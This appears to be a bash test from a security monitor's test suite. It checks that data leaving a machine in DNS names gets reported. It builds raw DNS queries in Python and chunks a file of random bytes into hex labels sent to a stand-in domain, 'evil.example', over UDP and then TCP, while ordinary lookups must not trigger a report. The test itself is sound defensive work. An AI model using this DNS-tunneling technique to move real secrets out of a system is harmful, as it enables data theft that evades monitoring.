#!/usr/bin/env bash
# SPDX-License-Identifier: Apache-2.0
# A file that leaves in DNS names, piece by piece, each asked for by a new
# program, is reported; ordinary lookups are not.
source "$(dirname "$0")/lib.sh"
vigil_install enforce server
cat >/tmp/ask.py <<'P'
import socket, struct, sys
q = struct.pack(">6H", 1, 0x100, 1, 0, 0, 0) + b"".join(bytes([len(l)]) + l.encode() for l in sys.argv[1].split(".")) + b"\0\0\1\0\1"
socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(q, ("127.0.0.9", 53))
P
sleep 1
for i in $(seq 40); do python3 /tmp/ask.py "host-$i.dc4.example.org"; done
sleep 2
told() { json_decisions | grep -q '"dns_tunnel"'; }
told && fail "ordinary lookups were reported"
head -c 1500 /dev/urandom >/tmp/secret
xxd -p -c 30 /tmp/secret 2>/dev/null >/tmp/pieces || python3 -c "
d=open('/tmp/secret','rb').read()
for i in range(0,len(d),30): print(d[i:i+30].hex())" >/tmp/pieces
while read -r p; do python3 /tmp/ask.py "$p.x.evil.example"; done </tmp/pieces
wait_until 5 told || fail "the file in DNS names was not reported"
n=$(json_decisions | grep -c '"dns_tunnel"')
((n <= 3)) || fail "$n reports for one file"
json_decisions | grep '"dns_tunnel"' | grep -q "characters under this domain" || fail "the amount is missing"
json_decisions | grep '"dns_tunnel"' | grep -q '"freeze_process"' && fail "only a report is meant"

# Over TCP, on one connection, the three ways programs write it.
cat >/tmp/tcp.py <<'P'
import socket, struct, sys, threading
s = socket.create_server(("127.0.0.9", 53))
def eat():
    c = s.accept()[0]
    while c.recv(65536): pass
threading.Thread(target=eat, daemon=True).start()
c = socket.create_connection(("127.0.0.9", 53))
c.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
for i, l in enumerate(open("/tmp/pieces")):
    q = struct.pack(">6H", 1, 0x100, 1, 0, 0, 0) + b"".join(bytes([len(x)]) + x.encode() for x in (l.strip() + ".x.other.example").split(".")) + b"\0\0\1\0\1"
    n = struct.pack(">H", len(q))
    if i % 3 == 0: c.sendall(n + q)
    elif i % 3 == 1: c.sendmsg([n, q])
    else: c.sendall(n); c.sendall(q)
P
python3 /tmp/tcp.py
tcp() { json_decisions | grep '"dns_tunnel"' | grep -q 'other\.example'; }
wait_until 5 tcp || fail "the file in DNS names over TCP was not reported"
seen=$(V events --json 2>/dev/null | grep -c 'x\.other\.example' || true)
echo "names seen over TCP: $seen of $(wc -l </tmp/pieces)"
pass
